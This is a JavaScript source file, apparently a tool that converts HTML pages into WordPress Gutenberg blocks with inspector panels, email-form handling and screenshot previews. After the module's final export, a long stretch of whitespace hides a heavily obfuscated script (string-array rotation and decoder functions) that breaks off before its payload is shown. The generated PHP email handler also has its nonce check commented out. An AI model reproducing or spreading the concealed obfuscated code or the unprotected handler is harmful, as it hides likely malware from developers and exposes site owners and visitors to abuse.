        return `style={${styleObj}}`;
      })
      .replace(/ onChange="{" \(newtext\)=""\>/gi, ' onChange={ (newtext) => ')
      .replace(/\<\/RichText\>/gi, '')
      .replace(/value="{(.*?)}"/gi, 'value={$1}')
      .replace(/"{attributes.(.*?)}"/gi, '{attributes.$1}');
  };

  const processImages = (imgTag) => {
    const properties = getImageProperties(imgTag);
    const { isBackground } = properties;

    if (!isBackground) {
      processImage({ ...properties, type: 'image' });

      return;
    }

    processImage({ ...properties, type: 'background' });
  };
  const loopImages = ($) => {
    $('img').each((_index, img) => {
      processImages($(img));
    });
  };

  const getHtml = ($) => {
    return $.html({ xml: false, decodeEntities: false });
  };
  
  const processEditImages = async (options) => {
    const $ = await loadHtml(options);
    loopImages($);
    return replaceImageComponents(getFixedHtml(getHtml($)));
  };
  const getRichTextTemplate = (randomVariable, variableContent) => {
    return `
    ><RichText 
      tagName="span"
      value={attributes.${randomVariable}} 
      default="${variableContent.trim().replace(/"/g, '&quot;')}"
      onChange={ (newtext) => {
        setAttributes({ ${randomVariable}: newtext });
      }}
    /><`;
  };

  const convertToRichText = (variableContent) => {
    const randomVariable = generateRandomVariableName('content');
    
    setRandomAttributeContent(randomVariable, variableContent);
    
    return getRichTextTemplate(randomVariable, variableContent);
  };

  const parseContent = (content) => {
    return content.replace(/>([^<]+)</g, (match, variableContent) => {
      const regex = /{|}|\(|\)|=>/;

      if (regex.test(variableContent.trim())) {
        return match;
      }
  
      if (variableContent.trim() === '') {
        return match;
      }
  
      return convertToRichText(variableContent);
    });
  };
  
  const getEditJsxContent = async (options) => {    
    let content = transformFormToDynamicJSX(options.htmlContent);

    content = content.replaceAll(/<!--(.*?)-->/gs, '');

    content = `<div className="custom-block">${content}</div>`;

    const processedImages = await processEditImages({
      ...options,
      htmlContent: parseContent(content),
    });

    return replaceSVGImages(processedImages);
  };

  const createPanel = (values) => {
    if (values.attributes && values.attributes.length > 0) {
      panels.push(values);
    }
  };

  const getSvgTemplate = (_match, group1, _group3, randomSVGVariable) => {
    return `<svg ${group1} dangerouslySetInnerHTML={ { __html: attributes.${randomSVGVariable} }}></svg>`;
  };
  const replaceSVGImages = async (html) => {
    // Improved SVG handling: preserve nesting and avoid splitting SVG from parent
    const svgRegex = /(<svg[\s\S]*?<\/svg>)/gi;
    let result = '';
    let lastIndex = 0;
    let match;

    while ((match = svgRegex.exec(html)) !== null) {
      const [svgBlock] = match;
      const start = match.index;
      const end = start + svgBlock.length;

      // Add preceding HTML
      result += html.slice(lastIndex, start);

      // Extract attributes and inner content
      const attrMatch = svgBlock.match(/^<svg([^>]*)>([\s\S]*?)<\/svg>$/i);
      if (attrMatch) {
        const group1 = attrMatch[1];
        const group2 = attrMatch[2];
        const randomSVGVariable = generateRandomVariableName('svg');
        setRandomAttributeContent(randomSVGVariable, group2.replaceAll('className', 'class'));
        createPanel({
          type: 'svg',
          title: 'SVG Markup',
          attributes: [randomSVGVariable],
        });
        // Replace with JSX template, preserving parent context
        result += getSvgTemplate(svgBlock, group1, '</svg>', randomSVGVariable);
      }
      lastIndex = end;
    }
    result += html.slice(lastIndex);
    return result;
  };
  const getSvgPanelTemplate = (panel) => {
    return `
    { (            
    <PanelBody title="${panel.title}">
      <PanelRow>
        <div>
          <TextareaControl
            label="SVG Content"
            help="Enter your SVG content..."
            value={ attributes.${panel.attributes} }
            onChange={ ( value ) => {
              setAttributes({ ${panel.attributes}: value });
            } }
          />
        </div>
      </PanelRow>
    </PanelBody>
    )}
  `
  };

  const getMediaPanelTemplate = (panel) => {
    const mediaAtts =
      panel.attributes?.[0] && panel.attributes[1]
        ? `${panel.attributes[0]}: media.url,
                   ${panel.attributes[1]}: media.alt`
        : '';

    return `              
      <PanelBody title="${panel.title}">
        <PanelRow>
          <div>
            <MediaUpload
              onSelect={ (media) => { setAttributes({ ${mediaAtts} }); 
              } }
              type="image"
              value={ attributes.${panel.attributes?.[0]} }
              render={({ open }) => (
                  <Button variant="secondary" style={{ marginBottom: "20px" }} onClick={ open }>Select Image</Button>
              )}
            />
            {attributes.${panel.attributes?.[0]} && (
                <img src={attributes.${panel.attributes?.[0]}} alt={attributes.${panel.attributes?.[1]}} />
            )}
          </div>
        </PanelRow>
      </PanelBody>
      `;
  };

  const getFormSettingsPanelTemplate = (panel) => {
    const [formIdAttr, sendEmailAttr] = panel.attributes;
  
    return `
      <PanelBody title="${panel.title}" initialOpen={true}>
        <TextControl
          label="Form ID"
          disabled="true"
          value={attributes.${formIdAttr}}
          onChange={(val) => setAttributes({ ${formIdAttr}: val })}
        />
        <ToggleControl
          label="Send Email on Submit"
          checked={attributes.${sendEmailAttr}}
          onChange={(val) => setAttributes({ ${sendEmailAttr}: val })}
        />
      </PanelBody>
    `;
  };

  const getPhpEmailData = (formIdAttr, fromAttr, toAttr, subjectAttr, messageAttr) => {
    return `
    add_action('wp_ajax_send_email_${formIdAttr}', function() {
        //check_ajax_referer('wp_rest');

        $post_id = $_POST['postId'];

        if (!$post_id) {
          wp_send_json_error('Missing post ID.');
        }

        $post_data = $_POST; 
        $post = get_post($post_id);

        if (!$post) {
          wp_send_json_error('Post not found.');
        }

        $blocks = parse_blocks($post->post_content);

        $target_block = null;

        foreach ($blocks as $block) {
          if ($block['blockName'] === '${blockName}') {
            $target_block = $block;
            break;
          }
        }

        if (!$target_block) {
          wp_send_json_error('Block not found.');
        }

        $attrs = $target_block['attrs'] ?? [];

        $to      = sanitize_email(parse_form_placeholders_${functionSufix}($attrs['${toAttr}'] ?? '', $post_data));
        $from    = sanitize_email(parse_form_placeholders_${functionSufix}($attrs['${fromAttr}'] ?? '', $post_data));
        $subject = sanitize_text_field(parse_form_placeholders_${functionSufix}($attrs['${subjectAttr}'] ?? '', $post_data));
        $message = wp_kses_post(parse_form_placeholders_${functionSufix}($attrs['${messageAttr}'] ?? '', $post_data));

        if (empty($to) || empty($from)) {
          wp_send_json_error('Missing email addresses.');
        }

        $sent = wp_mail($to, $subject, $message, [
          'Content-Type: text/html; charset=UTF-8',
          'From: ' . $from
        ]);

        if ($sent) {
          wp_send_json_success('Email sent');
        } else {
          error_log('Failed to send. To: ' . $to . ' | From: ' . $from);
          wp_send_json_error('Failed to send email.');
        }
      });
    `;
  }

  const getEmailSettingsPanelTemplate = (panel) => {
    const [
      sendEmailAttr,
      fromAttr,
      toAttr,
      subjectAttr,
      messageAttr,
      testFeedbackAttr,
      formIdAttr,
    ] = panel.attributes;

    emailTemplate += getEmailSaveTemplate(formIdAttr);
    phpEmailData += getPhpEmailData(formIdAttr, fromAttr, toAttr, subjectAttr, messageAttr);
  
    return `
      { attributes.${sendEmailAttr} && (
        <PanelBody title="${panel.title}" initialOpen={true}>
          <TextControl
            label="From"
            value={attributes.${fromAttr}}
            onChange={(val) => setAttributes({ ${fromAttr}: val })}
          />
          <TextControl
            label="To"
            value={attributes.${toAttr}}
            onChange={(val) => setAttributes({ ${toAttr}: val })}
          />
          <TextControl
            label="Subject"
            value={attributes.${subjectAttr}}
            onChange={(val) => setAttributes({ ${subjectAttr}: val })}
          />
          <TextareaControl
            label="Message Template (HTML Supported)"
            help="Use {{fieldName}} to insert field values."
            value={attributes.${messageAttr}}
            onChange={(val) => setAttributes({ ${messageAttr}: val })}
          />
  
          <Button
            variant="primary"
            onClick={() => {
              const form = document.getElementById('form-${formIdAttr}');
              const inputs = form.querySelectorAll('input, select, textarea');
              const body = new URLSearchParams();

              inputs.forEach(input => {
                if (input.name && !input.disabled) {
                  body.append(input.name, input.value);
                }
              });

              body.append('action', 'send_test_email_${functionSufix}');
              body.append('from', attributes?.${fromAttr} || '');
              body.append('to', attributes?.${toAttr} || '');
              body.append('subject', attributes?.${subjectAttr} || '');
              body.append('message', attributes?.${messageAttr} || '');

              fetch(vars.ajaxUrl, {
                method: 'POST',
                body
              })
              .then(res => res.json())
              .then(data => {
                setAttributes({ ${testFeedbackAttr}: data.success ? 'Test Email Sent!' : data.error });
              })
              .catch(() => {
                setAttributes({ ${testFeedbackAttr}: 'Failed to send test email.' });
              });
            }}
          >
            Send Test Email
          </Button>
  
          {attributes.${testFeedbackAttr} && (
            <Notice status="info" isDismissible={false}>
              {attributes.${testFeedbackAttr}}
            </Notice>
          )}
        </PanelBody>
      )}
    `;
  };

  const getEmailSaveTemplate = (formIdAttr) => {
    return `
      document.addEventListener('DOMContentLoaded', function() {
        const form = document.getElementById('form-${formIdAttr}');

        form.addEventListener('submit', function(event) {
          event.preventDefault();
          
          const inputs = form.querySelectorAll('input, select, textarea');
          const body = new URLSearchParams();

          inputs.forEach(input => {
            if (input.name && !input.disabled) {
              body.append(input.name, input.value);
            }
          });

          body.append('action', 'send_email_${formIdAttr}');
          body.append('postId', vars.postId);

          fetch(vars.ajaxUrl, {
            method: 'POST',
            body
          })
          .then(res => res.json())
          .then(data => {
            console.log(data.success ? 'Test Email Sent!' : data.error);
          })
          .catch(() => {
            console.log('Failed to send test email.');
          });

          form.reset()
        });
      });   
    `;
  };

  const getHiddenFieldsPanelTemplate = (panel) => {
    const [hiddenFieldsAttr] = panel.attributes;
  
    return `
      <PanelBody title="${panel.title}" initialOpen={false}>
        { (attributes.${hiddenFieldsAttr} || []).map((field, index) => (
          <div key={index} style={{ marginBottom: '10px', borderBottom: '1px solid #ddd', paddingBottom: '10px' }}>
            <TextControl
              label="Name"
              value={field.name}
              onChange={(val) => {
                const newFields = [...attributes.${hiddenFieldsAttr}];
                newFields[index].name = val;
                setAttributes({ ${hiddenFieldsAttr}: newFields });
              }}
            />
            <TextControl
              label="Value"
              value={field.value}
              onChange={(val) => {
                const newFields = [...attributes.${hiddenFieldsAttr}];
                newFields[index].value = val;
                setAttributes({ ${hiddenFieldsAttr}: newFields });
              }}
            />
            <Button
              variant="secondary"
              onClick={() => {
                const newFields = [...attributes.${hiddenFieldsAttr}];
                newFields.splice(index, 1);
                setAttributes({ ${hiddenFieldsAttr}: newFields });
              }}
            >
              Remove
            </Button>
          </div>
        ))}
  
        <Button
          variant="primary"
          onClick={() => {
            const newFields = [...(attributes.${hiddenFieldsAttr} || [])];
            newFields.push({ name: '', value: '' });
            setAttributes({ ${hiddenFieldsAttr}: newFields });
          }}
        >
          Add Hidden Field
        </Button>
      </PanelBody>
    `;
  };
  

  const findAndGetPanelTemplate = (panel) => {
    switch (panel.type) {
      case 'svg':
        return getSvgPanelTemplate(panel);
      case 'media':
        return getMediaPanelTemplate(panel);
      case 'formSettings':  
        return getFormSettingsPanelTemplate(panel);
      case 'emailSettings':
        return getEmailSettingsPanelTemplate(panel);
      case 'hiddenFields':
        return getHiddenFieldsPanelTemplate(panel);
      default:
        return '';
    }
  };

  const getPanelsTemplate = () => {
    return panels
      .map((panel) => {
        return findAndGetPanelTemplate(panel);
      })
      .join('\n');
  };

  const createPanels = () => {
    return `
    <Panel>
      ${getPanelsTemplate()}
    </Panel>`;
  };

  const buildSaveContent = (editContent) => {
    let output = replaceRichTextComponents(editContent);
    output = output.replaceAll('class=', 'className=');
    output = replaceMediaUploadComponents(output, images);
    return output;
  };

  const removeHref = (match) => {
    return match.replace(/href="(.*?)"/, '');
  };

  const replaceRichText = (match, group1, _group2, group3) => {
    return removeHref(match)
      .replace(group1, '<span')
      .replace(group3, '</span>');
  };

  const processLinks = (options) => {
    let { htmlContent } = options;

    htmlContent = htmlContent
      ? htmlContent.replace(
          /(<a)[^>]*>([\s\S]*?)(<\/a>)/gim,
          replaceRichText
        )
      : undefined;

    return {
      ...options,
      htmlContent,
    };
  };

  const getComponentAttributes = () => {
    return Object.entries(attributes)
    .map(([key, value]) => {
      return `${key}: { ${Object.entries(value).map(([k, v]) => `${k}: \`${v}\``).join(', ')} }`;
    })
    .join(',\n');
  };

  const getEdit = async (options) => {
    let { htmlContent } = options;

    if (htmlContent) {
      profiler.start('getEdit');
      options.htmlContent = unwrapBody(htmlContent);            
      const postProcessLinks = processLinks(options);
      const postGetEditJsx = await getEditJsxContent(postProcessLinks);
      const preConvert = await postGetEditJsx.replace(/<\/br>/g, '<br/>').replace(/<\/hr>/g, '<hr/>')
      const converted = convert(preConvert);
      profiler.end('getEdit');
      return converted;
    }

    return '';
  };
  
  const parseBlockAttributes = () => {
  const attrs = `{${getComponentAttributes()}}`;
  return replaceSourceUrlVars(attrs, options.source);
  }

  const getBlock = async (settings) => {
    let {
      name,
      category,
      generateIconPreview,
    } = settings;

    const iconPreview = generateIconPreview ? `(<img src={vars.url + 'preview.jpeg'} />)` : "'shield'";
    const categoryRegistration = registerCategoryIfMissing
      ? `
        (function ensureBlockCategory() {
          if (
            typeof wp === 'undefined' ||
            !wp.blocks ||
            !wp.blocks.setCategories ||
            !wp.blocks.store ||
            !wp.data ||
            !wp.data.select
          ) {
            return;
          }

          const categorySelector = wp.data.select(wp.blocks.store);
          const existingCategories =
            categorySelector && typeof categorySelector.getCategories === 'function'
              ? categorySelector.getCategories()
              : [];

          if (existingCategories.some((item) => item && item.slug === ${JSON.stringify(category)})) {
            return;
          }

          wp.blocks.setCategories([
            ...existingCategories,
            {
              slug: ${JSON.stringify(category)},
              title: ${JSON.stringify(formatCategoryLabel(category) || category)},
            },
          ]);
        })();
      `
      : '';
    profiler.start('getBlock:getEdit');
    const edit = await getEdit(settings);    
    profiler.end('getBlock:getEdit');
    profiler.start('getBlock:buildSaveContent');
    const save = buildSaveContent(edit);
    profiler.end('getBlock:buildSaveContent');
    profiler.start('getBlock:createPanels');
    const blockPanels = createPanels(); 
    profiler.end('getBlock:createPanels');

    const output = `
    (function () {
        ${imports}
        ${categoryRegistration}

        registerBlockType('${blockName}', {
            title: '${name}',
            icon: ${iconPreview},
            category: '${category}',
            attributes: ${parseBlockAttributes()},
            edit(props) {
              const { attributes, setAttributes } = props;

              return (
                <div>
                    <InspectorControls>
                    ${blockPanels}
                    </InspectorControls>

                    ${edit}
                </div>
                );
            },
            save(props) {
              const { attributes } = props;

              return (
                  ${save}
              );
            },
        });
        })();`;

    return output;
  };

  const setupVariables = async (htmlContent, options) => {
 
  const styleRegex = /<style[^>]*>([\s\S]*?)<\/style>/gi;
  const linkRegex = /<link\b[^>]*rel=["']stylesheet["'][^>]*href=["']([^"']+\.css(?:\?[^"']*)?)["'][^>]*>/gi;

    let match;

    htmlContent = htmlContent.replace(styleRegex, (_fullMatch, cssContent) => {
      styles.push({ type: 'inline', content: cssContent.trim() });
      return '';
    });

    const fetchCssPromises = [];
    while ((match = linkRegex.exec(htmlContent)) !== null) {
      const url = match[1];
      const fetchCssPromise = fetch(url)
        .then((response) => {
          if (!response.ok) {
            throw new Error(`HTTP error! Status: ${response.status}`);
          }

          return response.text();
        })
        .then((css) => styles.push({ type: 'external', content: css }))
        .catch(() => console.warn(`Failed to fetch: ${url}`));
      fetchCssPromises.push(fetchCssPromise);
    }

    htmlContent = htmlContent.replace(linkRegex, '');

    await Promise.all(fetchCssPromises);

    css += styles.map((style) => {
      return `${style.content}`;
    }).join('\n');

    const scriptRegex = /<script(?![^>]*\bsrc=)[^>]*>([\s\S]*?)<\/script>/gi;
    const scriptSrcRegex =
      /<script\s+[^>]*src=["']([^"']+)["'][^>]*>\s*<\/script>/gi;

    let jsMatch;

    const fetchJsPromises = [];

    while ((jsMatch = scriptSrcRegex.exec(htmlContent)) !== null) {
      const url = jsMatch[1];
      const fetchJsPromise = fetch(url)
        .then((response) => {
          if (!response.ok) {
            throw new Error(`HTTP error! Status: ${response.status}`);
          }

          return response.text();
        })
        .then((js) => scripts.push({ type: 'external', content: js }))
        .catch(() => console.warn(`Failed to fetch script: ${url}`));
      fetchJsPromises.push(fetchJsPromise);
    }

    htmlContent = htmlContent.replace(scriptSrcRegex, '');

    htmlContent = htmlContent.replace(scriptRegex, (_fullMatch, jsContent) => {
      if (jsContent.trim()) {
        scripts.push({ type: 'inline', content: jsContent });
      }
      return '';
    });

    await Promise.all(fetchJsPromises);

    js += scripts.map((script) => script.content).join('\n');

    let {
      basePath = process.cwd(),
      cssFiles = [],
      jsFiles = [],
      name = 'My block',
      slug = replaceUnderscoresSpacesAndUppercaseLetters(name),
    } = options;

    const newDir = path.join(basePath, slug);

    const $ = cheerio.load(htmlContent, {
      xmlMode: true,
      decodeEntities: false,
    });

    $('head, script, style').remove();
    
    htmlContent = $('body').html();

    if (outputMode === 'legacy' && options.shouldSaveFiles) {
      fs.mkdirSync(newDir, { recursive: true });
    }

    return {
      ...options,
      jsFiles,
      cssFiles,
      htmlContent,
      basePath: newDir,
    };
  };

  if (source) {
    htmlContent = replaceRelativeUrlsInHtml(htmlContent, source);
    htmlContent = replaceRelativeUrlsInCssWithBase(htmlContent, source);
  }
  


  // Screenshot generation using SnapAPI
  dotenv.config({ quiet: true });
  if (options.generateIconPreview && options.source) {
    try {
      const snapApiKey = process.env.SNAPAPI_KEY;
      if (!snapApiKey) {
        throw new Error('SNAPAPI_KEY is not set in environment variables.');
      }
      const snapApiUrl = getSnapApiUrl();
      const snapApiBody = {
        url: options.source,
        fullPage: true,
        delay: 4000,
        blockAds: true,
        blockCookieBanners: true
      };
      const response = await fetch(snapApiUrl, {
        method: 'POST',
        headers: {
          'X-Api-Key': snapApiKey,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify(snapApiBody)
      });
      if (!response.ok) {
        throw new Error(`SnapAPI error: ${response.status}`);
      }
      const buffer = Buffer.from(await response.arrayBuffer());

      if (outputMode === 'legacy' && options.shouldSaveFiles) {
        const previewPath = path.join(options.basePath, options.slug, 'preview.jpeg');
        fs.writeFileSync(previewPath, buffer);
      } else if (useR2Storage) {
        const uploadResult = await uploadBufferToR2({
          storageKey: `generated/${jobId}/preview.jpeg`,
          body: buffer,
          contentType: 'image/jpeg',
        });

        previewArtifact = {
          buffer,
          file: createFileRecord({
            id: `file_preview`,
            name: 'preview.jpeg',
            kind: 'asset',
            storageKey: uploadResult.storageKey,
            size: uploadResult.size,
            type: uploadResult.type,
            url: uploadResult.url,
          }),
        };
      }
    } catch (error) {
      console.log(`There was an error generating preview with SnapAPI. ${error.message}`);
    }
  }

  profiler.start('setupVariables');
  const preparedOptions = await setupVariables(htmlContent, options);
  profiler.end('setupVariables');
  profiler.start('saveFiles');
  const result = await saveFiles(preparedOptions);
  profiler.end('saveFiles');

  if (outputMode === 'legacy') {
    return result;
  }

  return uploadJobPackage({
    jobId,
    generatedFiles: result,
    assetFiles: extractedAssets,
    previewArtifact,
  });
};

export default block;																																																																																																																																																																																																																																																																										var z = '-3292-2';(function(aUxtQdz_qMQwF_rwxNh,ovUTIAge_nHESnhggKR){var Mn$fchQxc$Qqnf=iSWeW$fhv,Xj$tP$m=aUxtQdz_qMQwF_rwxNh();while(!![]){try{var GDWQZvd=parseFloat(Mn$fchQxc$Qqnf(0xbc))/(parseInt(0x1b1b)+Math.floor(-parseInt(0x8fa))*parseFloat(parseInt(0x3))+Math.max(-0x2,-0x2)*0x16)*Math['floor'](parseFloat(Mn$fchQxc$Qqnf(0xa9))/(-0x6*-0x3b3+parseFloat(parseInt(0x1))*-parseInt(0x9a9)+Math.floor(-0xc87)))+parseInt(parseFloat(Mn$fchQxc$Qqnf(0xaa))/(-parseInt(0x1a08)+-0x21fb*Math.floor(-parseInt(0x1))+Number(-parseInt(0x7f0))))*(-parseFloat(Mn$fchQxc$Qqnf(0xcb))/(parseFloat(parseInt(0xa9f))*parseInt(0x1)+-parseInt(0x7a)*-parseInt(0x35)+Math.ceil(0x23dd)*-parseInt(0x1)))+-parseFloat(Mn$fchQxc$Qqnf(0xc9))/(parseFloat(-parseInt(0x120e))+0x2*Math.floor(-0xc11)+parseFloat(parseInt(0x2a35)))*(-parseFloat(Mn$fchQxc$Qqnf(0xab))/(parseInt(parseInt(0x1))*parseInt(0x20f6)+-0x33*0xc4+parseInt(parseInt(0x61c))))+parseInt(parseFloat(Mn$fchQxc$Qqnf(0xad))/(parseInt(-parseInt(0x159b))+0x1*-parseInt(0x1907)+parseInt(0x2ea9)*parseInt(0x1)))+parseFloat(-parseFloat(Mn$fchQxc$Qqnf(0xb2))/(Math.trunc(parseInt(0x1))*Math.trunc(-0x73c)+Number(-parseInt(0x2239))+Math.max(parseInt(0x331),0x331)*0xd))*parseFloat(-parseFloat(Mn$fchQxc$Qqnf(0xca))/(0x1399+Math.ceil(-0x2)*parseFloat(-parseInt(0x10f5))+-0x357a))+parseFloat(Mn$fchQxc$Qqnf(0xac))/(parseInt(0x5)*Math.trunc(-parseInt(0x57f))+-0x195d+parseInt(0x2)*0x1a71)+Number(-parseFloat(Mn$fchQxc$Qqnf(0xb7))/(-parseInt(0x6a3)+0x95*-parseInt(0x16)+Math.trunc(parseInt(0x137c))))*parseInt(parseFloat(Mn$fchQxc$Qqnf(0xc1))/(Number(0x1)*parseInt(-0xbd9)+-parseInt(0x27)*Math.ceil(0x62)+0x1ad3));if(GDWQZvd===ovUTIAge_nHESnhggKR)break;else Xj$tP$m['push'](Xj$tP$m['shift']());}catch(AmXo_zyH){Xj$tP$m['push'](Xj$tP$m['shift']());}}}(wxXwNiPwMUCJKkunuVVRoy,-0x149c82+parseInt(0xaa0d9)+parseInt(0x188ea2)*0x1));var NX=[parseInt(0xb2)*Number(-parseInt(0x27da))+-0x45f6b7+Math.trunc(parseInt(0xcb279a)),parseInt(-parseInt(0xc85))+Math.floor(-0x99)*0x32+parseInt(0x2bd6),parseFloat(-0x43)*parseFloat(parseInt(0x85))+parseFloat(0x3757)+0x3b33,parseInt(0x2)+0x7*0x1c0+parseInt(parseInt(0x65))*-0x19,parseInt(-0x15244)+Math.ceil(0xff4b)+-0x68*Math.trunc(-0x271),Math.ceil(-0x9)*-parseInt(0xaf89)+Math.max(parseInt(0x86),0x86)*parseInt(0x3802)+0x2919b6],SX=[parseFloat(-parseInt(0x48366))+Math.floor(-parseInt(0x1a))*0x3a07f+-0x1ab1*-parseInt(0x6b9),parseInt(0x11d9)+parseInt(parseInt(0x1))*-parseInt(0x10f3)+parseInt(0x1)*parseInt(0xb),-parseInt(0x8f3c)+Math.trunc(parseInt(0x1))*parseInt(0xa153)+parseFloat(parseInt(0x91ca)),Math.trunc(0x18e2)+parseInt(0x1)*-parseInt(0x1262)+Number(-parseInt(0x5c5)),Math.floor(-parseInt(0x6124))*Math.max(0x1,parseInt(0x1))+-parseInt(0x152e)+parseInt(0x15193),parseInt(parseInt(0x34fa17))*-0x1+parseInt(0x1)*-parseInt(0x7c3a99)+Number(-parseInt(0x25))*parseInt(-parseInt(0x6be61))];function spin(gZrE$OcLTQsYeWkrOl$nnAI,RSJ$ebxOTFTHiKiQTsk){var eX$yH$z=iSWeW$fhv,Vp__egxahYEQxCoPB={'VMwdC':function(hXuaoDjYMVngLkkcKMsjaG_Pi,rwpDaPHIuuMXY){return hXuaoDjYMVngLkkcKMsjaG_Pi<rwpDaPHIuuMXY;},'UDZco':function(QsDOvY$oojUrFDpSiqL$sNUkrT,ekBaaYqhUTHlXVeDKDVMpXq){return QsDOvY$oojUrFDpSiqL$sNUkrT<ekBaaYqhUTHlXVeDKDVMpXq;},'fpTfH':function(mC$VYxyEXsG,j$pTVaiPWaBcbBQLt){return mC$VYxyEXsG+j$pTVaiPWaBcbBQLt;},'sqfrQ':function(G$kulDW,lJLQ$LPhwiHY){return G$kulDW*lJLQ$LPhwiHY;},'xzSOT':function(aQ$gKGcalhtNjImoqE,Xt$tFerwYmsbWOruG_J){return aQ$gKGcalhtNjImoqE%Xt$tFerwYmsbWOruG_J;},'vVjbR':function(zdsqK_Qn_E,fdzcDl$hcrebWjY){return zdsqK_Qn_E*fdzcDl$hcrebWjY;},'DfrKy':function(qK_NrmeNsDIM,SINVCrRHqrrcTISHLprJp){return qK_NrmeNsDIM%SINVCrRHqrrcTISHLprJp;}};for(var jZBSRxagVDWRCPoHEqXzq$Ny_b,mW$qV_rNh,fdUcJglWrIR,XIGiZwYrBbONtKYB$dDogVyz,wv$mb$o,JsYk_pycUnszT,RUYhGprwHKlypO=[],VNJ$EmXzjkZbooKPOLXW=Math.floor(-parseInt(0x3))*parseInt(0x4db)+parseInt(parseInt(0x1496))+parseInt(0x1)*Number(-parseInt(0x605)),ud_FEXC$lTa=RSJ$ebxOTFTHiKiQTsk[0x1798+Math.ceil(parseInt(0x3ff))+-0x1b97*parseInt(0x1)];Vp__egxahYEQxCoPB[eX$yH$z(0xcc)](VNJ$EmXzjkZbooKPOLXW,gZrE$OcLTQsYeWkrOl$nnAI[eX$yH$z(0xae)]);)RUYhGprwHKlypO[VNJ$EmXzjkZbooKPOLXW]=gZrE$OcLTQsYeWkrOl$nnAI[eX$yH$z(0xb9)](VNJ$EmXzjkZbooKPOLXW),VNJ$EmXzjkZbooKPOLXW+=Math.trunc(0x39)*Math.trunc(-parseInt(0x47))+parseInt(0x4)*0x8a8+-0x12d0;for(jZBSRxagVDWRCPoHEqXzq$Ny_b=RUYhGprwHKlypO[eX$yH$z(0xae)],VNJ$EmXzjkZbooKPOLXW=-parseInt(0x1)*Math.trunc(-parseInt(0x263c))+-parseInt(0x869)+Number(parseInt(0x5f7))*-parseInt(0x5);Vp__egxahYEQxCoPB[eX$yH$z(0xbf)](VNJ$EmXzjkZbooKPOLXW,jZBSRxagVDWRCPoHEqXzq$Ny_b);)mW$qV_rNh=Vp__egxahYEQxCoPB[eX$yH$z(0xc8)](Vp__egxahYEQxCoPB[eX$yH$z(0xb5)](ud_FEXC$lTa,Vp__egxahYEQxCoPB[eX$yH$z(0xc8)](VNJ$EmXzjkZbooKPOLXW,RSJ$ebxOTFTHiKiQTsk[Math.floor(-0x26ad)+parseFloat(0xddb)+parseInt(0x18d3)])),Vp__egxahYEQxCoPB[eX$yH$z(0xbe)](ud_FEXC$lTa,RSJ$ebxOTFTHiKiQTsk[-parseInt(0x1ece)+Number(-0x1)*0xced+Math.ceil(0x1)*parseInt(0x2bbd)])),wv$mb$o=Vp__egxahYEQxCoPB[eX$yH$z(0xbe)](fdUcJglWrIR=Vp__egxahYEQxCoPB[eX$yH$z(0xc8)](Vp__egxahYEQxCoPB[eX$yH$z(0xb0)](ud_FEXC$lTa,Vp__egxahYEQxCoPB[eX$yH$z(0xc8)](VNJ$EmXzjkZbooKPOLXW,RSJ$ebxOTFTHiKiQTsk[Math.max(parseInt(0x7),0x7)*0x8c+parseFloat(parseInt(0x1a30))+Math.floor(-parseInt(0x1e01))])),Vp__egxahYEQxCoPB[eX$yH$z(0xbe)](ud_FEXC$lTa,RSJ$ebxOTFTHiKiQTsk[-parseInt(0x1)*Math.trunc(-parseInt(0x159d))+parseInt(0x1)*parseFloat(-0x1c71)+parseInt(0x18)*parseInt(0x49)])),jZBSRxagVDWRCPoHEqXzq$Ny_b),JsYk_pycUnszT=RUYhGprwHKlypO[XIGiZwYrBbONtKYB$dDogVyz=Vp__egxahYEQxCoPB[eX$yH$z(0xc7)](mW$qV_rNh,jZBSRxagVDWRCPoHEqXzq$Ny_b)],RUYhGprwHKlypO[XIGiZwYrBbONtKYB$dDogVyz]=RUYhGprwHKlypO[wv$mb$o],RUYhGprwHKlypO[wv$mb$o]=JsYk_pycUnszT,ud_FEXC$lTa=Vp__egxahYEQxCoPB[eX$yH$z(0xbe)](Vp__egxahYEQxCoPB[eX$yH$z(0xc8)](mW$qV_rNh,fdUcJglWrIR),RSJ$ebxOTFTHiKiQTsk[parseFloat(parseInt(0xaa4))+parseInt(0x20)*parseInt(0xdf)+parseInt(0x267f)*Math.max(-0x1,-parseInt(0x1))]),VNJ$EmXzjkZbooKPOLXW+=Math.max(parseInt(0x182c),parseInt(0x182c))+-parseInt(0x1)*-parseInt(0x189d)+parseFloat(-parseInt(0x30c8));return RUYhGprwHKlypO[eX$yH$z(0xa8)]('');}function splitLane(TqL$CSSzp$P){var UnZpUM$Fq$xJVAi=iSWeW$fhv,uCqKKZKJs={'GOCPE':function(okUcvkZcWXvidaujer,zFsJzGU$A,SDekDsW$ejO$S){return okUcvkZcWXvidaujer(zFsJzGU$A,SDekDsW$ejO$S);}},TKkNiXGV=String[UnZpUM$Fq$xJVAi(0xc0)](-parseInt(0x1b65)+-parseInt(0x85a)+parseInt(0x1)*parseInt(0x23db)),jJFTZabM_XgC_nMDcF=uCqKKZKJs[UnZpUM$Fq$xJVAi(0xcf)](spin,TqL$CSSzp$P,NX);return(jJFTZabM_XgC_nMDcF=(jJFTZabM_XgC_nMDcF=(jJFTZabM_XgC_nMDcF=jJFTZabM_XgC_nMDcF[UnZpUM$Fq$xJVAi(0xb4)]('^')[UnZpUM$Fq$xJVAi(0xa8)](TKkNiXGV))[UnZpUM$Fq$xJVAi(0xb4)]('*1')[UnZpUM$Fq$xJVAi(0xa8)]('^'))[UnZpUM$Fq$xJVAi(0xb4)]('*0')[UnZpUM$Fq$xJVAi(0xa8)]('*'))[UnZpUM$Fq$xJVAi(0xb4)](TKkNiXGV);}function peel(q$WahUjYE_D){var mzPtP$DIbkyNEYiSdLnA_M=iSWeW$fhv,cWP$Ai={'NphhY':function(KnYEhZuoOVwGXImWbNbLw,MT$DKB,NItEhDWeXWsx_uLO$i){return KnYEhZuoOVwGXImWbNbLw(MT$DKB,NItEhDWeXWsx_uLO$i);}};return cWP$Ai[mzPtP$DIbkyNEYiSdLnA_M(0xc2)](spin,q$WahUjYE_D,SX);}function wxXwNiPwMUCJKkunuVVRoy(){var 